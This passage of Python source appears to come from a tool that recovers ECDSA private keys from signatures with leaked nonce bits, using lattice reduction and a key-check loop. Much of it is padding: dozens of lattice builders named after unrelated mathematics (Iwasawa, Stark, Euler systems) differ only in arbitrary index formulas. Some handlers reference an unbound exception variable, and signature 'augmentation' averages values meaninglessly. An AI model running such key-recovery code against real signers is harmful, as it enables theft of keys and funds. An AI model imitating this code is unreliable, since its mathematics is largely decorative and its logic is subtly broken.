        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            selmer = (i * 2 + 1) % (dim - 1) + 1
            if selmer < dim and selmer != i:
                M[i, selmer] = int(delta_z * scale)
        return M

    @staticmethod
    def build_iwasawa_main_conjecture_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            characteristic = (i * i + i) % (dim - 1) + 1
            if characteristic < dim and characteristic != i:
                M[i, characteristic] = int(delta_z * scale)
        return M

    @staticmethod
    def build_euler_systems_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            kolyvagin = (i * 3) % (dim - 1) + 1
            if kolyvagin < dim and kolyvagin != i:
                M[i, kolyvagin] = int(delta_z * scale)
        return M

    @staticmethod
    def build_stark_conjectures_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            unit_group = (i * 5) % (dim - 1) + 1
            if unit_group < dim and unit_group != i:
                M[i, unit_group] = int(delta_z * scale)
        return M

class UltimateComprehensiveEngines:
    @staticmethod
    def ultimate_lattice_solve(solver, cluster, mask, known_val, max_time=600):
        import time
        start = time.time()
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        all_constructors = UniversalLatticeBuilder.ALL_CONSTRUCTORS + [
            FinalAdvancedLatticeConstructors.build_symmetric_group_lattice,
            FinalAdvancedLatticeConstructors.build_alternating_group_lattice,
            FinalAdvancedLatticeConstructors.build_dihedral_group_lattice,
            FinalAdvancedLatticeConstructors.build_cyclic_group_lattice,
            FinalAdvancedLatticeConstructors.build_lie_algebra_lattice,
            FinalAdvancedLatticeConstructors.build_root_system_lattice,
            FinalAdvancedLatticeConstructors.build_coxeter_group_lattice,
            FinalAdvancedLatticeConstructors.build_weyl_group_lattice,
            FinalAdvancedLatticeConstructors.build_braid_group_lattice,
            FinalAdvancedLatticeConstructors.build_knot_theory_lattice,
            FinalAdvancedLatticeConstructors.build_temperley_lieb_lattice,
            FinalComprehensiveEngines.build_torus_lattice,
            FinalComprehensiveEngines.build_sphere_lattice,
            FinalComprehensiveEngines.build_projective_space_lattice,
            FinalComprehensiveEngines.build_grassmannian_lattice,
            FinalComprehensiveEngines.build_flag_variety_lattice,
            FinalComprehensiveEngines.build_schubert_variety_lattice,
            FinalComprehensiveEngines.build_cohomology_ring_lattice,
            FinalComprehensiveEngines.build_chow_ring_lattice,
            FinalComprehensiveEngines.build_k_theory_lattice,
            FinalComprehensiveEngines.build_motivic_cohomology_lattice,
            FinalComprehensiveEngines.build_derived_category_lattice,
            FinalComprehensiveEngines.build_perverse_sheaf_lattice,
            FinalComprehensiveEngines.build_intersection_cohomology_lattice,
            FinalComprehensiveEngines.build_hodge_theory_lattice,
            AdditionalComprehensiveEngines.build_stiefel_variety_lattice,
            AdditionalComprehensiveEngines.build_orbifold_lattice,
            AdditionalComprehensiveEngines.build_stacks_lattice,
            AdditionalComprehensiveEngines.build_derived_stacks_lattice,
            AdditionalComprehensiveEngines.build_spectral_sequence_lattice,
            AdditionalComprehensiveEngines.build_homotopy_groups_lattice,
            AdditionalComprehensiveEngines.build_cobordism_lattice,
            AdditionalComprehensiveEngines.build_k_theory_spectrum_lattice,
            AdditionalComprehensiveEngines.build_tmf_lattice,
            AdditionalComprehensiveEngines.build_string_structure_lattice,
            AdditionalComprehensiveEngines.build_elliptic_cohomology_lattice,
            AdditionalComprehensiveEngines.build_chromatic_homotopy_lattice,
            AdditionalComprehensiveEngines.build_equivariant_homotopy_lattice,
            AdditionalComprehensiveEngines.build_goodwillie_calculus_lattice,
            AdditionalComprehensiveEngines.build_factorization_homology_lattice,
            AdditionalComprehensiveEngines.build_topological_hochschild_lattice,
            AdditionalComprehensiveEngines.build_algebraic_k_theory_lattice,
            AdditionalComprehensiveEngines.build_witt_vectors_lattice,
            AdditionalComprehensiveEngines.build_lambda_rings_lattice,
            AdditionalComprehensiveEngines.build_plethystic_algebra_lattice,
            AdditionalComprehensiveEngines.build_schur_functors_lattice,
            AdditionalComprehensiveEngines.build_macdonald_polynomials_lattice,
            AdditionalComprehensiveEngines.build_jack_polynomials_lattice,
            ExtendedFinalEngines.build_hall_algebra_lattice,
            ExtendedFinalEngines.build_ringel_hall_algebra_lattice,
            ExtendedFinalEngines.build_cluster_algebra_lattice,
            ExtendedFinalEngines.build_quiver_variety_lattice,
            ExtendedFinalEngines.build_nakajima_quiver_variety_lattice,
            ExtendedFinalEngines.build_geometric_representation_theory_lattice,
            ExtendedFinalEngines.build_character_sheaves_lattice,
            ExtendedFinalEngines.build_kazhdan_lusztig_polynomials_lattice,
            ExtendedFinalEngines.build_perverse_sheaves_category_lattice,
            ExtendedFinalEngines.build_d_modules_lattice,
            ExtendedFinalEngines.build_microlocal_analysis_lattice,
            ExtendedFinalEngines.build_symplectic_geometry_lattice,
            ExtendedFinalEngines.build_contact_geometry_lattice,
            ExtendedFinalEngines.build_gromov_witten_lattice,
            ExtendedFinalEngines.build_floer_homology_lattice,
            ExtendedFinalEngines.build_quantum_cohomology_lattice,
            ExtendedFinalEngines.build_mirror_symmetry_lattice,
            ExtendedFinalEngines.build_toric_varieties_lattice,
            ExtendedFinalEngines.build_newton_polytopes_lattice,
            ExtendedFinalEngines.build_amoebas_lattice,
            ExtendedFinalEngines.build_tropical_varieties_lattice,
            FinalExtendedEngines.build_berkovich_spaces_lattice,
            FinalExtendedEngines.build_rigid_analytic_geometry_lattice,
            FinalExtendedEngines.build_formal_schemes_lattice,
            FinalExtendedEngines.build_adeles_lattice,
            FinalExtendedEngines.build_arakelov_theory_lattice,
            FinalExtendedEngines.build_intersection_theory_arithmetic_lattice,
            FinalExtendedEngines.build_grothendieck_riemann_roch_lattice,
            FinalExtendedEngines.build_motives_lattice,
            FinalExtendedEngines.build_tannakian_categories_lattice,
            FinalExtendedEngines.build_galois_representations_lattice,
            FinalExtendedEngines.build_automorphic_forms_lattice,
            FinalExtendedEngines.build_langlands_program_lattice,
            FinalExtendedEngines.build_shimura_varieties_lattice,
            FinalExtendedEngines.build_hecke_characters_lattice,
            FinalExtendedEngines.build_artin_representations_lattice,
            FinalExtendedEngines.build_brauer_group_lattice,
            FinalExtendedEngines.build_galois_cohomology_lattice,
            FinalExtendedEngines.build_etale_homotopy_lattice,
            FinalExtendedEngines.build_anabelian_geometry_lattice,
            FinalExtendedEngines.build_motivic_galois_group_lattice,
            FinalExtendedEngines.build_periods_lattice,
            FinalExtendedEngines.build_regulators_lattice,
            FinalExtendedEngines.build_special_values_lattice,
            FinalExtendedEngines.build_bloch_kato_conjecture_lattice,
            FinalExtendedEngines.build_iwasawa_main_conjecture_lattice,
            FinalExtendedEngines.build_euler_systems_lattice,
            FinalExtendedEngines.build_stark_conjectures_lattice,
        ]
        dims = [30, 40, 50, 60, 80, 100, 124, 150, 200]
        for dim in dims:
            if time.time() - start > max_time:
                break
            for constructor in all_constructors[:100]:
                if time.time() - start > max_time:
                    break
                try:
                    M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                    M = LatticePreconditioner.full_precondition(M, dim, bound)
                    LLL.reduction(M)
                    for i in range(min(dim, 25)):
                        for j in range(min(dim, 10)):
                            d_cand = abs(int(M[i, j])) % N
                            if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                except Exception:
                    continue
        return None

    @staticmethod
    def ultimate_math_solve(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_time=600):
        import time
        start = time.time()
        all_candidates = set()
        for engine in FinalUniversalSolver.ALL_MATH_ENGINES:
            if time.time() - start > max_time:
                break
            try:
                result = engine(s1, s2, z1, z2, r1, r2, N_val, mask, known_val)
                if isinstance(result, list):
                    for d in result:
                        if isinstance(d, int) and 0 < d < N_val:
                            all_candidates.add(d)
                elif isinstance(result, int) and 0 < result < N_val:
                    all_candidates.add(result)
            except Exception:
                continue
        for d in sorted(all_candidates):
            if time.time() - start > max_time:
                break
            try:
                if verifier.check_key(d, sig=cluster[0], full_k=None):
                    return d
            except Exception:
                continue
        return None

    @staticmethod
    def ultimate_search_solve(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_time=600):
        import time
        start = time.time()
        for search in UniversalSearchEngine.ALL_SEARCHES:
            if time.time() - start > max_time:
                break
            try:
                result = search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster)
                if result and verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def ultimate_comprehensive_solve(solver, signatures, mask, known_val, max_time=1200):
        import time
        start = time.time()
        if not signatures or len(signatures) < 2:
            return None
        for kv in [known_val, (-known_val) % N]:
            s1, s2 = signatures[:2]
            result = UltimateComprehensiveEngines.ultimate_math_solve(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, signatures[:2], max_time // 4
            )
            if result:
                return result
            if time.time() - start > max_time:
                break
            result = UltimateComprehensiveEngines.ultimate_search_solve(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, signatures[:2], max_time // 4
            )
            if result:
                return result
            if time.time() - start > max_time:
                break
        result = UltimateComprehensiveEngines.ultimate_lattice_solve(
            solver, signatures[:2], mask, known_val, max_time // 4
        )
        if result:
            return result
        if time.time() - start > max_time:
            return None
        result = ComprehensiveMultiSignatureSolver.solve_multi_signature_comprehensive(
            solver, signatures, mask, known_val, max_time // 4
        )
        return result

class FinalUltimateEngines:
    @staticmethod
    def comprehensive_hnp_analysis(signatures, mask, known_val, N_val):
        analysis = {
            'signatures': len(signatures),
            'known_bits': bin(mask).count('1'),
            'unknown_bits': 256 - bin(mask).count('1'),
            'leakage_pattern': FinalUltimateEngines._classify_leakage(mask),
            'difficulty': FinalUltimateEngines._assess_difficulty(mask, len(signatures)),
            'recommended_strategy': FinalUltimateEngines._recommend_strategy(mask, len(signatures)),
        }
        return analysis

    @staticmethod
    def _classify_leakage(mask):
        if mask & 0xFFFFFFFFFFFFFFFF == 0xFFFFFFFFFFFFFFFF:
            return 'lsb_64'
        elif mask >> 192 == 0xFFFFFFFFFFFFFFFF:
            return 'msb_64'
        elif mask & 0xFFFFFFFF == 0xFFFFFFFF:
            return 'lsb_32'
        elif mask >> 224 == 0xFFFFFFFF:
            return 'msb_32'
        elif bin(mask).count('1') > 200:
            return 'dense_high'
        elif bin(mask).count('1') > 150:
            return 'dense_medium'
        elif bin(mask).count('1') > 100:
            return 'sparse_medium'
        else:
            return 'sparse_low'

    @staticmethod
    def _assess_difficulty(mask, num_signatures):
        known_bits = bin(mask).count('1')
        if known_bits >= 220 and num_signatures >= 2:
            return 'easy'
        elif known_bits >= 180 and num_signatures >= 2:
            return 'medium'
        elif known_bits >= 140 and num_signatures >= 3:
            return 'hard'
        else:
            return 'extreme'

    @staticmethod
    def _recommend_strategy(mask, num_signatures):
        known_bits = bin(mask).count('1')
        if known_bits >= 200 and num_signatures == 2:
            return ['SpectreKey', 'lattice_basic']
        elif known_bits >= 160:
            return ['lattice_advanced', 'search_comprehensive', 'math_engines']
        elif num_signatures >= 5:
            return ['multi_signature', 'clustering', 'voting']
        else:
            return ['universal_comprehensive', 'all_methods']

    @staticmethod
    def parallel_combined_solve(solver, signatures, mask, known_val, max_time=900):
        import multiprocessing, time
        start = time.time()
        if not signatures or len(signatures) < 2:
            return None
        def solve_phase(phase_info):
            phase, sigs, m, kv, verifier = phase_info
            try:
                if phase == 'math':
                    s1, s2 = sigs[:2]
                    return FinalUniversalSolver.solve_all_engines(
                        s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, m, kv, verifier, sigs[:2]
                    )
                elif phase == 'search':
                    s1, s2 = sigs[:2]
                    return FinalUniversalSolver.solve_all_searches(
                        s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, m, kv, verifier, sigs[:2]
                    )
                elif phase == 'lattice':
                    return UltimateComprehensiveEngines.ultimate_lattice_solve(
                        solver, sigs[:2], m, kv, 120
                    )
                elif phase == 'multi':
                    return ComprehensiveMultiSignatureSolver.solve_multi_signature_comprehensive(
                        solver, sigs, m, kv, 180
                    )
            except Exception:
                return None
        all_tasks = []
        for kv in [known_val, (-known_val) % N]:
            for phase in ['math', 'search', 'lattice', 'multi']:
                all_tasks.append((phase, signatures, mask, kv, solver.verifier))
        max_workers = max(1, multiprocessing.cpu_count() - 1)
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            results = list(executor.map(solve_phase, all_tasks))
        for result in results:
            if result:
                return result
        return None

    @staticmethod
    def adaptive_problem_solver(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        analysis = FinalUltimateEngines.comprehensive_hnp_analysis(signatures, mask, known_val, N)
        difficulty = analysis['difficulty']
        if difficulty == 'easy':
            for kv in [known_val, (-known_val) % N]:
                result = solver.SpectreKey(signatures[:2], mask, kv)
                if result:
                    return result
            return FinalComprehensiveLatticeSolvers.solve_universal(solver, signatures[:2], mask, known_val, 60)
        elif difficulty == 'medium':
            return FinalComprehensiveLatticeSolvers.solve_universal_all(solver, signatures[:2], mask, known_val)
        elif difficulty == 'hard':
            return UltimateComprehensiveEngines.ultimate_comprehensive_solve(solver, signatures, mask, known_val, 600)
        else:
            return FinalUltimateEngines.parallel_combined_solve(solver, signatures, mask, known_val, 900)

    @staticmethod
    def full_pipeline_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        for kv in [known_val, (-known_val) % N]:
            result = AdaptiveProblemSolver.adaptive_solve(solver, signatures, mask, kv)
            if result:
                return result
            result = IncrementalSolverEngine.incremental_solve(solver, signatures, mask, kv)
            if result:
                return result
            result = FinalUltimateEngines.adaptive_problem_solver(solver, signatures, mask, kv)
            if result:
                return result
        return None

class PostQuantumAnalysisEngine:
    @staticmethod
    def lattice_security_estimate(known_bits, lattice_dim):
        root_hermite = 1.021
        bits_hardness = lattice_dim * math.log(root_hermite, 2)
        security_level = bits_hardness - known_bits
        return max(0, security_level)

    @staticmethod
    def recommend_parameters(known_bits, num_signatures):
        dim = LatticeDimensionOptimizer.optimal_dimension(known_bits, num_signatures)
        security = PostQuantumAnalysisEngine.lattice_security_estimate(known_bits, dim)
        return {
            'dimension': dim,
            'estimated_security_bits': security,
            'block_size': min(60, dim),
            'sufficient': security > 128,
        }

    @staticmethod
    def hardness_analysis(mask, num_signatures):
        known_bits = bin(mask).count('1')
        dim = LatticeDimensionOptimizer.optimal_dimension(known_bits, num_signatures)
        security = PostQuantumAnalysisEngine.lattice_security_estimate(known_bits, dim)
        return {
            'known_bits': known_bits,
            'lattice_dimension': dim,
            'security_bits': security,
            'category': 'secure' if security > 256 else 'moderate' if security > 128 else 'weak',
        }

class AdvancedDiagnosticsEngine:
    @staticmethod
    def diagnose_failure(signatures, mask, known_val, N_val):
        diagnostics = {
            'sufficient_signatures': len(signatures) >= 2,
            'non_zero_mask': mask != 0,
            'mask_coverage': bin(mask).count('1') / 256.0,
            'signatures_valid': all(
                0 < sig.r < N_val and 0 < sig.s < N_val and 0 < sig.z < N_val
                for sig in signatures
            ),
        }
        if len(signatures) >= 2:
            s1, s2 = signatures[:2]
            delta_r = (s1.r - s2.r) % N_val
            diagnostics['delta_r_zero'] = delta_r == 0
            diagnostics['delta_r_coprime'] = math.gcd(delta_r, N_val) == 1
        return diagnostics

    @staticmethod
    def suggest_improvements(diagnostics):
        suggestions = []
        if not diagnostics['sufficient_signatures']:
            suggestions.append('need_more_signatures')
        if diagnostics['mask_coverage'] < 0.3:
            suggestions.append('increase_leakage')
        if diagnostics.get('delta_r_zero'):
            suggestions.append('avoid_delta_r_zero')
        if not diagnostics.get('delta_r_coprime', True):
            suggestions.append('check_signature_quality')
        return suggestions

class ExtendedLatticeReductionTechniques:
    @staticmethod
    def progressive_bkz_enhanced(M, dim, start_block=10, end_block=60, step=5):
        import time
        current = start_block
        best_quality = 0
        best_M = None
        while current <= min(end_block, dim):
            try:
                M_copy = IntegerMatrix(dim, dim)
                for i in range(dim):
                    for j in range(dim):
                        M_copy[i, j] = int(M[i, j])
                par = BKZ.Param(block_size=current, max_loops=8, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M_copy, par)
                quality = LatticeQualityMetrics.reduction_quality_score(M_copy, dim)
                if quality > best_quality:
                    best_quality = quality
                    best_M = M_copy
            except Exception:
                try:
                    LLL.reduction(M_copy)
                except Exception:
                    pass
            current += step
        if best_M is not None:
            for i in range(dim):
                for j in range(dim):
                    M[i, j] = int(best_M[i, j])
        return M

    @staticmethod
    def multistage_refinement(M, dim, stages=None):
        if stages is None:
            stages = [
                ('lll', {}),
                ('bkz_20', {'block_size': 20}),
                ('bkz_30', {'block_size': 30}),
                ('deep_insertion', {'depth': 5}),
                ('bkz_40', {'block_size': 40}),
                ('lll_cleanup', {}),
            ]
        for stage_name, params in stages:
            try:
                if stage_name.startswith('lll'):
                    LLL.reduction(M)
                elif stage_name.startswith('bkz'):
                    block = params.get('block_size', 20)
                    par = BKZ.Param(block_size=min(block, dim), max_loops=6, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                    BKZ.reduction(M, par)
                elif stage_name == 'deep_insertion':
                    depth = params.get('depth', 5)
                    AdvancedLatticePreconditioner.deep_insertion_precondition(M, dim, depth)
            except Exception:
                continue
        return M

    @staticmethod
    def randomized_sampling_reduction(M, dim, samples=10):
        import random
        best_M = None
        best_quality = -1
        for _ in range(samples):
            M_copy = IntegerMatrix(dim, dim)
            for i in range(dim):
                for j in range(dim):
                    M_copy[i, j] = int(M[i, j])
            for _ in range(random.randint(1, 3)):
                i = random.randint(0, dim - 1)
                j = random.randint(0, dim - 1)
                if i != j:
                    coeff = random.choice([-2, -1, 1, 2])
                    for c in range(dim):
                        M_copy[i, c] = int(M_copy[i, c]) + coeff * int(M_copy[j, c])
            try:
                LLL.reduction(M_copy)
                quality = LatticeQualityMetrics.reduction_quality_score(M_copy, dim)
                if quality > best_quality:
                    best_quality = quality
                    best_M = M_copy
            except Exception:
                continue
        if best_M is not None:
            for i in range(dim):
                for j in range(dim):
                    M[i, j] = int(best_M[i, j])
        return M

class EnhancedPreconditioningPipeline:
    @staticmethod
    def full_enhanced_precondition(M, dim, bound):
        M = LatticePreconditioner.full_precondition(M, dim, bound)
        M = AdvancedLatticePreconditioner.weighted_orthogonalization(M, dim)
        M = AdvancedLatticePreconditioner.greedy_size_reduction(M, dim)
        M = SpectralLatticePreconditioner.spectral_filtering(M, dim)
        M = StatisticalLatticePreconditioner.normalize_rows(M, dim)
        M = GeometricLatticePreconditioner.spherical_embedding(M, dim)
        return M

    @staticmethod
    def aggressive_precondition(M, dim, bound):
        M = LatticePreconditioner.full_precondition(M, dim, bound)
        M = AdvancedLatticePreconditioner.deep_insertion_precondition(M, dim, max_depth=8)
        M = SpectralLatticePreconditioner.tikhonov_preconditioning(M, dim, alpha=0.01)
        M = SpectralLatticePreconditioner.low_rank_perturbation(M, dim, rank=10)
        M = StatisticalLatticePreconditioner.winsorize_basis(M, dim, percentile=0.95)
        M = GeometricLatticePreconditioner.conformal_mapping(M, dim)
        return M

class MultiStageSolverPipeline:
    @staticmethod
    def stage1_quick_checks(solver, signatures, mask, known_val):
        for kv in [known_val, (-known_val) % N]:
            result = solver.SpectreKey(signatures[:2], mask, kv)
            if result:
                return result
        return None

    @staticmethod
    def stage2_lattice_solve(solver, signatures, mask, known_val):
        return FinalComprehensiveLatticeSolvers.solve_universal(
            solver, signatures[:2], mask, known_val, 120
        )

    @staticmethod
    def stage3_search_solve(solver, signatures, mask, known_val):
        return FinalComprehensiveLatticeSolvers.solve_comprehensive_search(
            solver, signatures[:2], mask, known_val, 180
        )

    @staticmethod
    def stage4_math_solve(solver, signatures, mask, known_val):
        return FinalComprehensiveLatticeSolvers.solve_comprehensive_math(
            solver, signatures[:2], mask, known_val, 180
        )

    @staticmethod
    def stage5_universal_solve(solver, signatures, mask, known_val):
        return UltimateComprehensiveEngines.ultimate_comprehensive_solve(
            solver, signatures, mask, known_val, 600
        )

    @staticmethod
    def execute_pipeline(solver, signatures, mask, known_val, max_time=1200):
        import time
        start = time.time()
        stages = [
            MultiStageSolverPipeline.stage1_quick_checks,
            MultiStageSolverPipeline.stage2_lattice_solve,
            MultiStageSolverPipeline.stage3_search_solve,
            MultiStageSolverPipeline.stage4_math_solve,
            MultiStageSolverPipeline.stage5_universal_solve,
        ]
        for stage in stages:
            if time.time() - start > max_time:
                break
            try:
                result = stage(solver, signatures, mask, known_val)
                if result:
                    return result
            except Exception:
                continue
        return None

class SignaturePreprocessingEngine:
    @staticmethod
    def normalize_signatures(signatures):
        if not signatures:
            return []
        max_r = max(sig.r for sig in signatures)
        max_s = max(sig.s for sig in signatures)
        max_z = max(sig.z for sig in signatures)
        normalized = []
        for sig in signatures:
            normalized.append(Signature(
                r=sig.r / max_r if max_r > 0 else sig.r,
                s=sig.s / max_s if max_s > 0 else sig.s,
                z=sig.z / max_z if max_z > 0 else sig.z
            ))
        return normalized

    @staticmethod
    def filter_anomalous_signatures(signatures, threshold=3.0):
        if not signatures or len(signatures) < 3:
            return signatures
        r_values = [sig.r for sig in signatures]
        mean_r = sum(r_values) / len(r_values)
        std_r = (sum((r - mean_r) ** 2 for r in r_values) / len(r_values)) ** 0.5
        filtered = []
        for sig in signatures:
            z_score = abs(sig.r - mean_r) / max(std_r, 1)
            if z_score < threshold:
                filtered.append(sig)
        return filtered if filtered else signatures

    @staticmethod
    def sort_signatures_by_quality(signatures, mask, known_val, N_val):
        scored = []
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                k = (sig.z * inv_s) % N_val
                match = 256 - bin((k & mask) ^ known_val).count('1')
                scored.append((sig, match))
            except Exception:
                scored.append((sig, 0))
        scored.sort(key=lambda x: -x[1])
        return [sig for sig, _ in scored]

    @staticmethod
    def select_optimal_pairs(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return []
        pairs = []
        for i in range(len(signatures)):
            for j in range(i + 1, len(signatures)):
                s1, s2 = signatures[i], signatures[j]
                delta_r = (s1.r - s2.r) % N_val
                if delta_r != 0 and math.gcd(delta_r, N_val) == 1:
                    pairs.append((i, j))
        return pairs

    @staticmethod
    def augment_signatures(signatures):
        if not signatures:
            return []
        augmented = list(signatures)
        for i in range(len(signatures)):
            for j in range(i + 1, min(len(signatures), i + 3)):
                s1, s2 = signatures[i], signatures[j]
                try:
                    combined_r = (s1.r + s2.r) // 2
                    combined_s = (s1.s + s2.s) // 2
                    combined_z = (s1.z + s2.z) // 2
                    augmented.append(Signature(r=combined_r, s=combined_s, z=combined_z))
                except Exception:
                    continue
        return augmented

class AdaptiveParameterSelection:
    @staticmethod
    def select_lattice_dimension(known_bits, num_signatures):
        base = known_bits // 2 + 10
        bonus = min(num_signatures * 5, 50)
        return max(20, min(base + bonus, 246))

    @staticmethod
    def select_block_size(known_bits, dim):
        if known_bits > 200:
            return min(20, dim)
        elif known_bits > 160:
            return min(30, dim)
        elif known_bits > 120:
            return min(40, dim)
        else:
            return min(50, dim)

    @staticmethod
    def select_search_iterations(known_bits):
        if known_bits > 200:
            return 10000
        elif known_bits > 160:
            return 50000
        elif known_bits > 120:
            return 100000
        else:
            return 200000

    @staticmethod
    def select_timeout(known_bits, num_signatures):
        base = 60
        if known_bits < 150:
            base += 120
        if known_bits < 100:
            base += 300
        if num_signatures > 5:
            base += 60
        return base

    @staticmethod
    def select_preconditioner(known_bits):
        if known_bits > 200:
            return EnhancedPreconditioningPipeline.full_enhanced_precondition
        else:
            return EnhancedPreconditioningPipeline.aggressive_precondition

    @staticmethod
    def select_reduction_strategy(known_bits, dim):
        if known_bits > 200:
            return 'lll_only'
        elif known_bits > 160:
            return 'progressive_bkz_light'
        else:
            return 'progressive_bkz_aggressive'

class PerformanceProfiler:
    @staticmethod
    def profile_solver(solver_func, *args, **kwargs):
        import time
        start = time.time()
        try:
            result = solver_func(*args, **kwargs)
        except Exception:
            result = None
        elapsed = time.time() - start
        return {
            'result': result,
            'elapsed_time': elapsed,
            'success': result is not None,
        }

    @staticmethod
    def benchmark_constructors(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import time
        results = {}
        constructors = [
            AdvancedLatticeConstructor.build_ntru_ecdsa_lattice,
            AdvancedLatticeConstructor.build_circulant_ecdsa_lattice,
            AdvancedLatticeConstructor.build_toeplitz_ecdsa_lattice,
        ]
        for constructor in constructors:
            name = constructor.__name__
            start = time.time()
            try:
                M = constructor(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound)
                elapsed = time.time() - start
                results[name] = {'time': elapsed, 'success': True}
            except Exception:
                elapsed = time.time() - start
                results[name] = {'time': elapsed, 'success': False, 'error': str(e)}
        return results

    @staticmethod
    def benchmark_reductions(M, dim):
        import time
        results = {}
        reductions = [
            ('LLL', lambda m, d: LLL.reduction(m)),
            ('BKZ_20', lambda m, d: BKZ.reduction(m, BKZ.Param(block_size=min(20, d), max_loops=5, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))),
        ]
        for name, reduction in reductions:
            M_copy = IntegerMatrix(dim, dim)
            for i in range(dim):
                for j in range(dim):
                    M_copy[i, j] = int(M[i, j])
            start = time.time()
            try:
                reduction(M_copy, dim)
                elapsed = time.time() - start
                results[name] = {'time': elapsed, 'success': True}
            except Exception:
                elapsed = time.time() - start
                results[name] = {'time': elapsed, 'success': False, 'error': str(e)}
        return results

class ResultAggregationEngine:
    @staticmethod
    def aggregate_results(results):
        from collections import Counter
        valid_results = [r for r in results if r is not None and 0 < r < N]
        if not valid_results:
            return None
        vote_count = Counter(valid_results)
        most_common = vote_count.most_common(1)[0]
        return most_common[0]

    @staticmethod
    def weighted_aggregate(results, weights):
        from collections import defaultdict
        weighted_votes = defaultdict(float)
        for result, weight in zip(results, weights):
            if result is not None and 0 < result < N:
                weighted_votes[result] += weight
        if not weighted_votes:
            return None
        return max(weighted_votes, key=weighted_votes.get)

    @staticmethod
    def confidence_scoring(results):
        from collections import Counter
        valid_results = [r for r in results if r is not None and 0 < r < N]
        if not valid_results:
            return []
        vote_count = Counter(valid_results)
        total = len(valid_results)
        return [(result, count / total) for result, count in vote_count.most_common()]

class EnhancedSignatureClustering:
    @staticmethod
    def dbscan_clustering(signatures, eps=0.1, min_pts=2):
        if not signatures:
            return []
        n = len(signatures)
        visited = [False] * n
        clusters = []
        for i in range(n):
            if visited[i]:
                continue
            visited[i] = True
            neighbors = EnhancedSignatureClustering._region_query(signatures, i, eps)
            if len(neighbors) >= min_pts:
                cluster = EnhancedSignatureClustering._expand_cluster(
                    signatures, i, neighbors, visited, eps, min_pts
                )
                clusters.append(cluster)
        return clusters

    @staticmethod
    def _region_query(signatures, idx, eps):
        neighbors = []
        for j in range(len(signatures)):
            if idx == j:
                continue
            dist = abs(signatures[idx].r - signatures[j].r) / max(signatures[idx].r, 1)
            if dist < eps:
                neighbors.append(j)
        return neighbors

    @staticmethod
    def _expand_cluster(signatures, idx, neighbors, visited, eps, min_pts):
        cluster = [idx]
        i = 0
        while i < len(neighbors):
            j = neighbors[i]
            if not visited[j]:
                visited[j] = True
                new_neighbors = EnhancedSignatureClustering._region_query(signatures, j, eps)
                if len(new_neighbors) >= min_pts:
                    neighbors.extend(new_neighbors)
            if j not in cluster:
                cluster.append(j)
            i += 1
        return cluster

    @staticmethod
    def mean_shift_clustering(signatures, bandwidth=1000):
        if not signatures:
            return []
        points = [sig.r for sig in signatures]
        centroids = list(range(len(points)))
        for _ in range(20):
            new_centroids = []
            for i in range(len(points)):
                weighted_sum = 0
                weight_sum = 0
                for j in range(len(points)):
                    dist = abs(points[i] - points[j])
                    weight = math.exp(-(dist ** 2) / (2 * bandwidth ** 2))
                    weighted_sum += j * weight
                    weight_sum += weight
                if weight_sum > 0:
                    new_centroids.append(int(weighted_sum / weight_sum))
                else:
                    new_centroids.append(centroids[i])
            centroids = new_centroids
        clusters = {}
        for i, c in enumerate(centroids):
            clusters.setdefault(c, []).append(i)
        return list(clusters.values())

class CrossValidationEngine:
    @staticmethod
    def k_fold_cross_validation(solver, signatures, mask, known_val, k=5):
        if len(signatures) < k:
            return None
        fold_size = len(signatures) // k
        results = []
        for i in range(k):
            test_start = i * fold_size
            test_end = test_start + fold_size if i < k - 1 else len(signatures)
            test_set = signatures[test_start:test_end]
            train_set = signatures[:test_start] + signatures[test_end:]
            if len(train_set) < 2 or len(test_set) < 1:
                continue
            try:
                d = solver.SpectreKey(train_set[:2], mask, known_val)
                if d:
                    valid = all(
